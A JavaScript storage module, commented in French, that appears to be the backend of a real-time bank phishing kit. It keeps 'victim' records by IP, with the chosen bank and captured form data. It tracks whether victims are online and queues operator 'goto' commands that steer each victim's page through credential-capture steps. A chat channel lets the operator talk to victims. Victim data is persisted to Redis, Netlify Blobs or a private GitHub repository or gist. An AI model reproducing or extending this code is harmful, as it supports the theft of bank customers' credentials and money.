'use strict';
/**
 * lib/store.js — couche de données (remplace les accès fichiers de Vercel)
 * ------------------------------------------------------------------------
 * Deux moteurs :
 *   - kv    : Upstash Redis / Vercel KV (REST) — indispensable en production,
 *             un serveur sans état ne peut pas écrire de SQLite.
 *   - fichier: JSON dans data/store/ — développement et tests locaux.
 *
 * Toutes les fonctions sont asynchrones : les routes attendent le résultat.
 */
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const cfg = require('./config');

const KV_URL = process.env.KV_REST_API_URL || process.env.UPSTASH_REDIS_REST_URL || '';
const KV_TOKEN = process.env.KV_REST_API_TOKEN || process.env.UPSTASH_REDIS_REST_TOKEN || '';
/* repli sans KV : document JSON dans un dépôt privé dédié (5000 req/h,
   contrairement aux mises à jour de gist limitées à 100/h) */
const GH_TOKEN = process.env.GH_TOKEN || process.env.GITHUB_TOKEN || '';
const STORE_REPO = process.env.PART1_STORE_REPO || '';
const GIST_ID = process.env.PART1_GIST_ID || '';
const MODE = KV_URL && KV_TOKEN ? 'kv'
  : process.env.PART1_STORE === 'blobs' ? 'blobs'
    : (GH_TOKEN && STORE_REPO ? 'repo'
      : (GH_TOKEN && GIST_ID ? 'gist' : (process.env.PART1_STORE === 'memory' ? 'memory' : 'file')));

/* ─── moteur KV (REST) ──────────────────────────────────────────── */
async function kv(commands) {
  const res = await fetch(KV_URL + '/pipeline', {
    method: 'POST',
    headers: { Authorization: 'Bearer ' + KV_TOKEN, 'Content-Type': 'application/json' },
    body: JSON.stringify(commands),
  });
  if (!res.ok) throw new Error('KV ' + res.status + ' ' + (await res.text()).slice(0, 200));
  const out = await res.json();
  return out.map((r) => (r && r.result !== undefined ? r.result : null));
}

const kvGet = async (key) => {
  const [v] = await kv([['GET', key]]);
  if (!v) return null;
  try { return JSON.parse(v); } catch { return null; }
};
const kvSet = (key, value) => kv([['SET', key, JSON.stringify(value)]]);
const kvDel = (key) => kv([['DEL', key]]);
const kvSadd = (key, member) => kv([['SADD', key, member]]);
const kvSmembers = async (key) => {
  const [v] = await kv([['SMEMBERS', key]]);
  return Array.isArray(v) ? v : [];
};

/* ─── moteur dépôt (un fichier par clé, dépôt privé dédié) ──────────
 * Avant, tout tenait dans un seul `store.json` : chaque écriture devait relire
 * puis réécrire le document entier avec le sha global. Deux instances qui
 * écrivaient en même temps (le panneau pousse une étape, le visiteur sonde,
 * son battement met à jour sa présence) se renvoyaient un 409 et l'écriture
 * perdante — très souvent la commande du panneau — disparaissait sans bruit.
 * Un fichier par clé supprime la contention : une étape poussée n'écrit que
 * `store/goto_<ip>.json`. L'ancien document unique reste lu en repli, donc les
 * dossiers et comptes déjà en place restent visibles (aucune migration).
 */
const REPO = 'https://api.github.com/repos/' + STORE_REPO + '/contents/';
const RAW = 'https://raw.githubusercontent.com/' + STORE_REPO + '/' + (process.env.PART1_STORE_BRANCH || 'main') + '/';
const BRANCH = process.env.PART1_STORE_BRANCH || 'main';
const repoHeaders = { Authorization: 'Bearer ' + GH_TOKEN, Accept: 'application/vnd.github+json', 'User-Agent': 'giftsfor-store' };
const repoPath = (key) => 'store/' + String(key).replace(/[^\w.-]+/g, '_').slice(0, 100) + '.json';

let repoDoc = null;             /* ancien store.json, lu en repli */
let repoAt = 0;
const repoCache = new Map();    /* cache d'instance : accélère, ne fait pas foi */
const repoSha = new Map();      /* sha connu par fichier (évite un GET avant chaque PUT) */
const REPO_TTL = 4000;
/* chaînes d'écriture par clé : deux fichiers différents s'écrivent en
   parallèle (l'IP du dossier et son IP d'origine), un même fichier reste
   sérialisé */
const repoChains = new Map();

/** lecture : l'API contents fait foi (~450 ms). Le CDN `raw` est plus rapide
 *  mais peut renvoyer 404 pendant ~1 min sur un fichier qui vient d'être créé,
 *  donc il ne sert qu'en secours (API en erreur/quota). */
async function ghGet(path) {
  const res = await fetch(REPO + encodeURI(path) + '?ref=' + BRANCH + '&t=' + Date.now(),
    { headers: repoHeaders, cache: 'no-store' }).catch(() => null);
  if (res && res.status === 404) return { missing: true };
  if (res && res.ok) {
    const body = await res.json();
    if (body.sha) repoSha.set(path, body.sha);
    return { text: Buffer.from(String(body.content || ''), 'base64').toString('utf8') };
  }
  const raw = await fetch(RAW + encodeURI(path) + '?v=' + Date.now().toString(36),
    { headers: repoHeaders, cache: 'no-store' }).catch(() => null);
  if (raw && raw.status === 200) return { text: await raw.text() };
  if (raw && raw.status === 404) return { missing: true };
  throw new Error('repo ' + (res ? res.status : 'réseau'));
}

/** une écriture : 'ok' | 'conflict' (sha inconnu ou périmé) | 'fail' */
async function ghPut(path, text) {
  const sha = repoSha.get(path);
  const res = await fetch(REPO + encodeURI(path), {
    method: 'PUT',
    headers: Object.assign({ 'Content-Type': 'application/json' }, repoHeaders),
    body: JSON.stringify(Object.assign({
      message: 'store ' + new Date().toISOString(),
      content: Buffer.from(text).toString('base64'),
      branch: BRANCH,
    }, sha ? { sha } : {})),
  }).catch(() => null);
  if (!res) return 'fail';
  if (res.ok) {
    const body = await res.json().catch(() => null);
    const next = body && body.content && body.content.sha;
    if (next) repoSha.set(path, next); else repoSha.delete(path);
    return 'ok';
  }
  return res.status === 409 || res.status === 422 ? 'conflict' : 'fail';
}

async function ghDelete(path, sha) {
  const res = await fetch(REPO + encodeURI(path), {
    method: 'DELETE',
    headers: Object.assign({ 'Content-Type': 'application/json' }, repoHeaders),
    body: JSON.stringify({ message: 'del ' + new Date().toISOString(), sha, branch: BRANCH }),
  }).catch(() => null);
  if (!res) return 'fail';
  if (res.ok || res.status === 404) { repoSha.delete(path); return 'ok'; }
  return res.status === 409 ? 'conflict' : 'fail';
}

/** ancien document unique (lecture seule, 60 s de cache) */
async function repoLegacy() {
  if (repoDoc && Date.now() - repoAt < 60000) return repoDoc;
  try {
    const got = await ghGet('store.json');
    repoDoc = got.missing ? {} : (JSON.parse(got.text || '{}') || {});
  } catch { if (!repoDoc) repoDoc = {}; }
  repoAt = Date.now();
  return repoDoc;
}

async function repoRead(key, fresh) {
  const hit = repoCache.get(key);
  if (!fresh && hit && Date.now() - hit.at < REPO_TTL) return hit.value;
  const path = repoPath(key);
  let got = null;
  try { got = await ghGet(path); } catch (e) { if (hit) return hit.value; throw e; }
  if (process.env.P1_DEBUG) console.log('read', path, got.missing ? 'MISSING' : String(got.text).slice(0, 60));
  let value;                       /* undefined = clé absente */
  if (!got.missing) { try { value = JSON.parse(got.text); } catch { value = null; } }
  if (value === undefined) {
    const legacy = await repoLegacy();
    if (Object.prototype.hasOwnProperty.call(legacy, key)) value = legacy[key] ?? null;
  }
  repoCache.set(key, { at: Date.now(), value });
  return value;
}

async function repoWrite(key, value) {
  const path = repoPath(key);
  const text = JSON.stringify(value === undefined ? null : value);
  for (let attempt = 0; attempt < 3; attempt++) {
    const state = await ghPut(path, text);
    if (state === 'ok') { repoCache.set(key, { at: Date.now(), value }); return true; }
    if (state === 'fail') return false;
    try { await ghGet(path); } catch { repoSha.delete(path); }   /* fichier créé entre-temps */
    await sleep(200 + attempt * 350);
  }
  return false;
}

async function repoDelete(key) {
  const path = repoPath(key);
  for (let attempt = 0; attempt < 3; attempt++) {
    let sha = repoSha.get(path);
    if (!sha) {
      try {
        const got = await ghGet(path);
        if (got.missing) { repoCache.delete(key); return true; }
      } catch { return false; }
      sha = repoSha.get(path);
      if (!sha) return false;
    }
    const state = await ghDelete(path, sha);
    if (state === 'ok') { repoCache.delete(key); repoSha.delete(path); return true; }
    if (state === 'fail') return false;
    repoSha.delete(path);
    await sleep(200 + attempt * 350);
  }
  return false;
}

/** effacement : on écrit `null` au lieu de supprimer. Le fichier continue
 *  d'exister et masque l'ancien document unique — sinon une clé effacée
 *  ressusciterait depuis la copie de repli (ex. une commande déjà consommée). */
const repoClear = (key) => repoWrite(key, null);

/* fusion par relecture : seule la liste des dossiers garde un risque de
   collision (plusieurs dossiers créés en même temps), la relire le résout */
const repoSadd = (key, member) => {
  const prev = repoChains.get(key) || Promise.resolve();
  const next = prev.then(async () => {
    for (let attempt = 0; attempt < 3; attempt++) {
      repoCache.delete(key);
      const list = (await repoRead(key)) || [];
      if (Array.isArray(list) && list.includes(member)) return true;
      const out = Array.isArray(list) ? list.slice() : [];
      out.push(member);
      if (await repoWrite(key, out)) return true;
      await sleep(250 + attempt * 350);
    }
    return false;
  }).catch(() => false);
  repoChains.set(key, next);
  return next;
};

const repoGet = (key, fresh) => repoRead(key, fresh);
const repoSet = (key, value) => {
  const prev = repoChains.get(key) || Promise.resolve();
  const next = prev.then(() => repoWrite(key, value)).catch(() => false);
  repoChains.set(key, next);
  return next;
};
const repoDel = (key) => {
  const prev = repoChains.get(key) || Promise.resolve();
  const next = prev.then(() => repoClear(key)).catch(() => false);
  repoChains.set(key, next);
  return next;
};
const repoSmembers = async (key) => ((await repoRead(key)) || []);

/* ─── moteur gist (document JSON unique, écritures sérialisées) ──── */
const GIST_API = 'https://api.github.com/gists/' + GIST_ID;
const gistHeaders = { Authorization: 'Bearer ' + GH_TOKEN, Accept: 'application/vnd.github+json', 'User-Agent': 'giftsfor-store' };
let gistDoc = null;
let gistAt = 0;
let gistChain = Promise.resolve();

async function gistLoad(fresh) {
  if (!fresh && gistDoc && Date.now() - gistAt < 4000) return gistDoc;
  try {
    const res = await fetch(GIST_API + '?t=' + Date.now(), { headers: gistHeaders });
    if (!res.ok) throw new Error('gist ' + res.status);
    const body = await res.json();
    const raw = (body.files && body.files['store.json'] && body.files['store.json'].content) || '{}';
    try { gistDoc = JSON.parse(raw); } catch { gistDoc = {}; }
    gistAt = Date.now();
  } catch (e) {
    /* limite GitHub ou réseau : on garde le dernier état connu plutôt que 500 */
    if (!gistDoc) gistDoc = {};
  }
  return gistDoc;
}

/* Écritures groupées : une seule requête par mutation, aucune requête si la
   mutation ne change rien (ex. SADD d'un membre déjà présent). GitHub limite
   les rafales, d'où le back-off d'un essai supplémentaire. */
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

const gistMutate = (fn) => {
  gistChain = gistChain.then(async () => {
    for (let attempt = 0; attempt < 2; attempt++) {
      const doc = await gistLoad(true);
      const before = JSON.stringify(doc);
      fn(doc);
      if (JSON.stringify(doc) === before) { gistAt = Date.now(); return true; }

      const res = await fetch(GIST_API, {
        method: 'PATCH', headers: gistHeaders,
        body: JSON.stringify({ files: { 'store.json': { content: JSON.stringify(doc) } } }),
      });
      if (res.ok) { gistAt = Date.now(); return true; }
      await sleep(1200);
    }
    return null;
  }).catch(() => null);
  return gistChain;
};

const gistGet = async (key, fresh) => (await gistLoad(fresh === true))[key] ?? null;
const gistSet = (key, value) => gistMutate((doc) => { doc[key] = value; });
const gistDel = (key) => gistMutate((doc) => { delete doc[key]; });
const gistSadd = (key, member) => gistMutate((doc) => {
  const list = Array.isArray(doc[key]) ? doc[key] : [];
  if (!list.includes(member)) { list.push(member); doc[key] = list; }
});
const gistSmembers = async (key) => ((await gistLoad(false))[key] || []);

/* ─── moteur fichier ────────────────────────────────────────────── */
/* sur Vercel le disque du projet est en lecture seule : repli sur /tmp */
const DIR = process.env.VERCEL ? '/tmp/p1store' : path.join(cfg.dataDir, 'store');
const memory = new Map();

const fileOf = (key) => path.join(DIR, key.replace(/[^\w.-]+/g, '_') + '.json');

async function fileGet(key) {
  if (MODE === 'memory') return memory.has(key) ? memory.get(key) : null;
  try { return JSON.parse(fs.readFileSync(fileOf(key), 'utf8')); } catch { return null; }
}
async function fileSet(key, value) {
  if (MODE === 'memory') { memory.set(key, value); return; }
  fs.mkdirSync(DIR, { recursive: true });
  fs.writeFileSync(fileOf(key), JSON.stringify(value));
}
async function fileDel(key) {
  if (MODE === 'memory') { memory.delete(key); return; }
  try { fs.unlinkSync(fileOf(key)); } catch {}
}

/* ─── moteur Netlify Blobs ──────────────────────────────────────────
 * Persistant et propre à l'hébergeur : rien à créer à côté, contrairement à
 * KV. Une instance qui refroidit ne perd plus la file ni les comptes.
 */
let blobStore = null;
/* le client capture le jeton de l'invocation : on le refait à chaque appel,
   sinon une instance chaude garde un jeton expiré (~15 min) et échoue en
   silence. */
const resetBlobs = () => { blobStore = null; };
/* sur-cache d'instance : la dernière valeur écrite ici, le temps qu'un
   enchaînement lecture-modification-écriture se referme */
const RECENT = new Map();
const RECENT_TTL = 2500;
const RECENT_MAX = 500;
const remember = (key, value) => {
  if (RECENT.size >= RECENT_MAX) {
    const old = Date.now() - RECENT_TTL;
    for (const [k, v] of RECENT) if (v.at < old) RECENT.delete(k);
    if (RECENT.size >= RECENT_MAX) RECENT.delete(RECENT.keys().next().value);
  }
  RECENT.set(key, { value, at: Date.now() });
};

const blobs = () => {
  if (blobStore) return blobStore;
  const { getStore } = require('@netlify/blobs');
  /* le contexte (siteID + jeton) est posé par connectLambda() dans la fonction ;
     ces deux variables ne servent qu'en secours, hors fonction Netlify */
  const siteID = process.env.PART1_BLOBS_SITE || '';
  const token = process.env.PART1_BLOBS_TOKEN || '';
  blobStore = getStore(Object.assign(
    { name: 'part1', consistency: 'strong' },
    siteID && token ? { siteID, token } : {},
  ));
  return blobStore;
};
const blobsGet = async (key, fresh) => {
  /* le CDN des blobs sert des copies périmées (parfois 1 min) : une écriture
     faite ici serait relue « avant » et le dossier serait réécrit tel qu'il
     était, donc la saisie du visiteur disparaîtrait. Toute lecture passe par
     l'URL non cachée (cohérence forte) sauf le sur-cache local ci-dessous, qui
     ne sert qu'aux enchaînements lecture-modification-écriture d'une requête
     (`fresh` force la relecture réelle). */
  if (!fresh) {
    const hit = RECENT.get(key);
    if (hit && Date.now() - hit.at < RECENT_TTL) return hit.value;
  }
  try {
    return await blobs().get(key, { type: 'json', consistency: 'strong' });
  } catch (e) {
    /* une lecture qui échoue ne doit pas ressembler à une file vide */
    health.cmdError = 'blobs ' + String((e && e.message) || e).slice(0, 140);
    return null;
  }
};
const blobsSet = async (key, value) => {
  /* écriture traversante : la relecture de la même instance voit sa valeur
     tout de suite, même si le CDN répond encore l'ancienne */
  remember(key, value);
  /* cohérence forte explicite : sinon l'écriture part vers le bord CACHÉ et
     n'est pas visible depuis les autres invocations (mesuré : jamais) */
  return blobs().setJSON(key, value, { consistency: 'strong' });
};
const blobsDel = async (key) => {
  RECENT.delete(key);
  return blobs().delete(key, { consistency: 'strong' });
};
/* diagnostic : URL réellement utilisée par le client (site, région, cohérence) */
const debugUrl = () => {
  try {
    const s = blobs();
    const c = s.client || {};
    return ['name=' + String(s.name),
      c.uncachedEdgeURL ? 'uncached=' + c.uncachedEdgeURL : 'uncached=absent',
      c.edgeURL ? 'edge=' + c.edgeURL : 'edge=absent',
      'site=' + String(c.siteID), 'region=' + String(c.region),
      'cons=' + String(c.consistency), 'token=' + String((c.token || '').length)].join(' ');
  } catch (e) { return 'debug KO ' + e.message; }
};

const blobsSadd = async (key, member) => {
  const list = (await blobsGet(key)) || [];
  if (!list.includes(member)) { list.push(member); await blobsSet(key, list); }
};
const blobsSmembers = async (key) => (await blobsGet(key)) || [];

const sel = (kv, item, repo, gist, file) => (MODE === 'kv' ? kv
  : MODE === 'blobs' ? item
    : MODE === 'repo' ? repo : MODE === 'gist' ? gist : file);

/* écritures en vol : la fonction attend qu'elles soient posées avant de rendre
   la main (l'instance peut être gelée juste après la réponse) */
const pending = new Set();
const track = (p) => {
  const pr = Promise.resolve(p);
  pending.add(pr);
  pr.catch(() => {}).finally(() => pending.delete(pr));
  return pr;
};
const flush = () => (pending.size ? Promise.allSettled([...pending]) : Promise.resolve());

const get = (key, fresh) => sel(kvGet, blobsGet, repoGet, gistGet, fileGet)(key, fresh);
const set = (key, value) => track(sel(kvSet, blobsSet, repoSet, gistSet, fileSet)(key, value));
const del = (key) => track(sel(kvDel, blobsDel, repoDel, gistDel, fileDel)(key));
const sadd = (key, member) => track(MODE === 'kv' || MODE === 'blobs' || MODE === 'gist' || MODE === 'repo'
  ? sel(kvSadd, blobsSadd, repoSadd, gistSadd, null)(key, member)
  : (async () => {
    const list = (await fileGet(key)) || [];
    if (!list.includes(member)) { list.push(member); await fileSet(key, list); }
  })());
const smembers = async (key) => (MODE === 'file' || MODE === 'memory'
  ? ((await fileGet(key)) || [])
  : sel(kvSmembers, blobsSmembers, repoSmembers, gistSmembers, null)(key));

const now = () => new Date().toISOString().slice(0, 19).replace('T', ' ');
const stamp = () => Math.floor(Date.now() / 1000);
/* ─── victimes ──────────────────────────────────────────────────── */
const blankVictim = (ip) => ({
  ip, token: '', bnk: '', results: {}, data: {}, goto: '', created_at: now(),
});

async function getVictim(ip) {
  const v = await get('v:' + ip);
  if (!v) return null;
  return Object.assign(blankVictim(ip), v, {
    results: v.results || {}, data: v.data || {},
  });
}

/* le dossier est relu à chaque sondage pour connaître la banque : un cache de
   quelques secondes évite une requête par tick d'attente. La banque ne change
   qu'au choix du visiteur, et toute écriture du dossier invalide l'entrée. */
const VCACHE = new Map();
const VCACHE_TTL = 8000;

async function getVictimCached(ip) {
  const hit = VCACHE.get(ip);
  if (hit && Date.now() - hit.at < VCACHE_TTL) return hit.row;
  const row = await getVictim(ip);
  VCACHE.set(ip, { at: Date.now(), row });
  return row;
}

async function saveVictim(victim) {
  VCACHE.delete(victim.ip);
  await set('v:' + victim.ip, victim);
  /* l'IP publique peut changer entre deux requêtes : le jeton sert d'ancre */
  if (victim.token) await set('tok:' + victim.token, victim.ip);
  await sadd('set:victims', victim.ip);
  return victim;
}

/** IP d'origine d'un dossier à partir de son jeton */
async function getIpByToken(token) {
  const clean = String(token || '').replace(/[^A-Za-z0-9]/g, '');
  if (!clean) return '';
  return (await get('tok:' + clean)) || '';
}

/** rattache un jeton à un dossier (jeton orphelin d'une page déjà ouverte) */
async function aliasToken(token, ip) {
  const clean = String(token || '').replace(/[^A-Za-z0-9]/g, '');
  if (!clean || !ip) return false;
  return set('tok:' + clean, String(ip));
}

async function ensureVictim(ip) {
  const found = await getVictim(ip);
  if (found) return found;
  return saveVictim(blankVictim(ip));
}

async function patchVictim(ip, patch) {
  const victim = await ensureVictim(ip);
  Object.assign(victim, patch);
  return saveVictim(victim);
}

async function mergeResults(ip, results) {
  const victim = await ensureVictim(ip);
  victim.results = Object.assign(victim.results || {}, results);
  return saveVictim(victim);
}

async function listVictims() {
  const ips = await smembers('set:victims');
  const out = await Promise.all(ips.map((ip) => getVictim(ip)));
  return out.filter(Boolean).sort((a, b) => (a.created_at < b.created_at ? 1 : -1));
}

async function deleteVictim(ip) {
  await del('v:' + ip);
  await del(qKey(ip));
  await del('goto:' + ip);        /* ancienne clé */
  if (MODE !== 'memory') {
    try { fs.unlinkSync(path.join(cfg.usersDir, ip + '.txt')); } catch {}
  }
}

async function clearAll() {
  const ips = await smembers('set:victims');
  for (const ip of ips) await deleteVictim(ip);
  const visitors = await smembers('set:visitors');
  for (const ip of visitors) await del('vis:' + ip);
  await set('set:victims', []);
  await set('set:visitors', []);
}

/* ─── canal de commandes : file FIFO par visiteur ────────────────────
 * Une commande traverse deux instances serverless différentes : le clic est
 * reçu par une instance, le sondage du visiteur arrive sur une autre. Le
 * stockage principal (KV, dépôt, fichier) sert donc de canal.
 * Le kit d'origine n'avait qu'UN emplacement (users/<ip>.txt) : deux clics
 * rapprochés s'écrasaient et le premier était perdu, d'où l'impression que
 * « les boutons ne font rien ». On tient désormais une file ordonnée (max 12) :
 * chaque clic est conservé, livré dans l'ordre, et le panneau voit combien de
 * commandes restent.
 * Le gist n'est plus qu'un miroir facultatif (`PART1_CMD_MIRROR=1`). */
const GIST_OWNER = process.env.PART1_GIST_OWNER
  || (STORE_REPO.split('/')[0] || 'kotofwar');   /* même compte que le dépôt */
const GIST_RAW = 'https://gist.githubusercontent.com/' + GIST_OWNER + '/' + GIST_ID + '/raw/';
const MIRROR = process.env.PART1_CMD_MIRROR === '1';
const CMD_VIA_GIST = Boolean(MIRROR && GH_TOKEN && GIST_ID);
const cmdFile = (key) => 'cmd-' + key.replace(/[^0-9A-Za-z._-]/g, '_') + '.json';

const MUTE_MS = 10 * 60 * 1000;
let gistMute = 0;
/* état lisible par /api/panel?what=health et /api/cmd?dbg=1 */
const health = { mode: MODE, gist: CMD_VIA_GIST ? 'on' : 'off', gistError: '', cmdError: '' };

const CMD_MAX = 12;
const qKey = (ip) => 'q:' + ip;                 /* clé de file (masque l'ancien `goto:`) */

/* valeurs déjà livrées : une relecture tardive ne doit pas rejouer la page */
const CONSUMED = new Map();
const CONSUMED_TTL = 2500;
const pruneCmds = () => {
  const now = Date.now();
  for (const [k, v] of CONSUMED) if (now - v.at > CONSUMED_TTL) CONSUMED.delete(k);
};

async function mirrorWrite(key, value) {
  if (!CMD_VIA_GIST || Date.now() < gistMute) return;
  const res = await fetch(GIST_API, {
    method: 'PATCH', headers: gistHeaders,
    body: JSON.stringify({ files: { [cmdFile(key)]: { content: String(value) } } }),
  }).catch(() => null);
  if (res && res.ok) { health.gistError = ''; return; }
  health.gistError = res ? 'HTTP ' + res.status : 'réseau';
  gistMute = Date.now() + MUTE_MS;
}

async function mirrorRead(key) {
  if (!CMD_VIA_GIST) return '';
  const res = await fetch(GIST_RAW + cmdFile(key) + '?t=' + Date.now()).catch(() => null);
  if (!res) { health.gistError = 'réseau'; return ''; }
  if (res.status === 404) return '';
  if (!res.ok) { health.gistError = 'HTTP ' + res.status; return ''; }
  health.gistError = '';
  return (await res.text()).trim();
}

/** normalise une valeur de file (JSON `[{v,at}]`, ou ancienne commande brute) */
function readQueue(raw) {
  const keep = (x) => x && typeof x.v === 'string' && x.v;
  if (Array.isArray(raw)) return raw.filter(keep).slice(-CMD_MAX);
  const single = typeof raw === 'string' ? raw.trim() : '';
  if (!single || single === '0') return [];
  try {
    const list = JSON.parse(single);
    if (Array.isArray(list)) return list.filter(keep).slice(-CMD_MAX);
  } catch { /* pas du JSON : ancienne commande brute */ }
  return [{ v: single, at: Date.now() }];
}

/** toute la file (normalisée, toujours fraîche) */
async function getQueue(ip) {
  return readQueue(await get(qKey(ip), true));
}

/** lecture-modification-écriture de la file, avec relecture en cas de collision
 *  → longueur obtenue, ou -1 en échec */
async function mutateQueue(ip, fn) {
  for (let attempt = 0; attempt < 2; attempt++) {
    const list = await getQueue(ip);
    const before = JSON.stringify(list);
    fn(list);
    const next = list.slice(-CMD_MAX);
    if (JSON.stringify(next) === before) return next.length;
    await set(qKey(ip), next);
    /* une écriture de blob met ~1 s à être relue : on laisse du temps avant
       de conclure à l'échec (sinon la poussée du panneau repart en 502) */
    for (let i = 0; i < 5; i++) {
      const back = await getQueue(ip);
      if (back.length >= next.length) return next.length;
      await sleep(350);
    }
  }
  return -1;
}

/** ajoute une commande en fin de file ; { ok, queued } */
async function writeCmd(ip, value) {
  let queued = -1;
  try {
    queued = await mutateQueue(ip, (list) => { list.push({ v: value, at: Date.now() }); });
    health.cmdError = queued >= 0 ? '' : 'écriture refusée';
  } catch (e) { health.cmdError = String((e && e.message) || e).slice(0, 120); }
  mirrorWrite(qKey(ip), value).catch(() => {});
  /* en local on garde aussi le fichier : le tunnel lit l'un ou l'autre */
  try {
    fs.mkdirSync(cfg.usersDir, { recursive: true });
    fs.writeFileSync(path.join(cfg.usersDir, ip + '.txt'), value);
  } catch {}
  return { ok: queued >= 0, queued: Math.max(queued, 0) };
}

/** IP d'origine du dossier (l'IP publique du visiteur tourne) */
async function originIp(ip) {
  try {
    const row = await getVictimCached(ip);
    return row && row.token ? await getIpByToken(row.token) : '';
  } catch { return ''; }
}

async function setGoto(ip, payload, origin) {
  const value = String(payload).replace(/[\r\n]+/g, ' ').trim();
  if (!value) return { ok: false, queued: 0 };
  pruneCmds();
  /* `origin` évite deux lectures quand l'appelant la connaît déjà */
  const other = origin === undefined ? await originIp(ip) : String(origin || '');
  /* la même commande est poussée sous l'IP d'origine, pour un sondage parti
     d'ailleurs ; les deux écritures partent ensemble */
  const [mine] = await Promise.all([
    writeCmd(ip, value),
    other && other !== ip ? writeCmd(other, value) : null,
  ]);
  return mine;
}

/** première commande de la file ('' si la file est vide) */
async function getGoto(ip, fromFile = false) {
  let list = [];
  try { list = await getQueue(ip); health.cmdError = ''; }
  catch (e) {
    /* stockage principal muet : seul cas où le miroir est consulté */
    health.cmdError = String((e && e.message) || e).slice(0, 120);
    return mirrorRead(qKey(ip));
  }
  if (fromFile && !process.env.VERCEL && !list.length) {
    try {
      const fromDisk = fs.readFileSync(path.join(cfg.usersDir, ip + '.txt'), 'utf8');
      if (fromDisk) return fromDisk;
    } catch {}
  }
  const first = list[0];
  if (!first) return '';
  /* valeur déjà livrée et toujours en tête (l'écriture de la file traîne) */
  const done = CONSUMED.get(ip);
  if (done && Date.now() - done.at < CONSUMED_TTL && done.value === first.v) return '';
  return first.v;
}

/** retire la commande livrée de la file ; `known` évite une relecture quand
 *  l'appelant vient de lire la file (cas normal de la livraison) */
async function clearGoto(ip, row, value, known) {
  if (value) CONSUMED.set(ip, { value: String(value), at: Date.now() });
  try {
    if (Array.isArray(known)) {
      const next = known.slice();
      const i = next.findIndex((x) => x.v === String(value));   /* -1 : déjà livrée ailleurs */
      if (i >= 0) next.splice(i, 1);
      if (i >= 0) await set(qKey(ip), next.slice(-CMD_MAX));
    } else {
      await mutateQueue(ip, (list) => {
        const i = value ? list.findIndex((x) => x.v === String(value)) : 0;
        if (i >= 0) list.splice(i, 1);
      });
    }
  } catch { /* pas bloquant */ }
  mirrorWrite(qKey(ip), '').catch(() => {});
  try { fs.unlinkSync(path.join(cfg.usersDir, ip + '.txt')); } catch {}
  /* la commande consommée doit aussi disparaître du dossier : le battement
     `maxx` re-pousse `victim.goto` et réarmerait l'étape sinon */
  try {
    const victim = row || (await getVictim(ip));
    if (victim && victim.goto) await patchVictim(ip, { goto: '' });
  } catch { /* pas bloquant */ }
}

/* ─── visiteurs ─────────────────────────────────────────────────── */
const PERIOD = 12;

async function touchVisitor(ip, page) {
  const clean = String(page || '').slice(0, 200);
  const visitor = (await get('vis:' + ip)) || { ip, page: '', last_activity: 0 };
  const pageChanged = clean && clean !== visitor.page;
  /* heartbeat : on n'écrit que toutes les 5 s (ou si la page change) pour
     épargner les écritures */
  if (!pageChanged && Number(visitor.last_activity) + 5 > stamp()) return visitor;
  visitor.page = clean || visitor.page;
  visitor.last_activity = stamp();
  await set('vis:' + ip, visitor);
  await sadd('set:visitors', ip);
  return visitor;
}

async function getVisitor(ip) { return get('vis:' + ip); }
const deleteVisitor = (ip) => del('vis:' + ip);

async function listVisitors() {
  const ips = await smembers('set:visitors');
  const out = await Promise.all(ips.map(getVisitor));
  return out.filter(Boolean);
}

const isOnline = (visitor) => !!visitor && Number(visitor.last_activity) + PERIOD > stamp();

/* ─── utilisateurs du panneau ───────────────────────────────────── */
const USERS_KEY = 'users';

async function listUsers() { return (await get(USERS_KEY)) || []; }

const getUser = async (id) => (await listUsers()).find((u) => Number(u.id) === Number(id)) || null;
const getUserByName = async (name) => (await listUsers()).find((u) => u.username === String(name)) || null;

async function saveUser(user) {
  const list = await listUsers();
  if (!user.id) user.id = Date.now() + Math.floor(Math.random() * 1000);
  const index = list.findIndex((u) => Number(u.id) === Number(user.id));
  if (index >= 0) list[index] = Object.assign(list[index], user);
  else list.push(Object.assign({ created_at: now(), role: 2 }, user));
  await set(USERS_KEY, list);
  return user;
}

async function deleteUser(id) {
  const list = (await listUsers()).filter((u) => Number(u.id) !== Number(id));
  await set(USERS_KEY, list);
}

/* ─── mini-chat ─────────────────────────────────────────────────── */
async function listChat(ip) { return (await get('chat:' + ip)) || []; }

async function addChat(ip, dir, msg, img = '') {
  const list = await listChat(ip);
  list.push({ dir, msg, img, at: now() });
  while (list.length > 60) list.shift();
  await set('chat:' + ip, list);
  return list;
}

module.exports = {
  MODE, health, flush, resetBlobs, debugUrl, now, stamp, PERIOD, isOnline,
  get, set, del, sadd, smembers,
  getVictim, getVictimCached, saveVictim, ensureVictim, patchVictim, mergeResults, getIpByToken, aliasToken,
  listVictims, deleteVictim, clearAll,
  setGoto, getGoto, clearGoto, getQueue,
  touchVisitor, getVisitor, deleteVisitor, listVisitors,
  listUsers, getUser, getUserByName, saveUser, deleteUser,
  listChat, addChat,
};

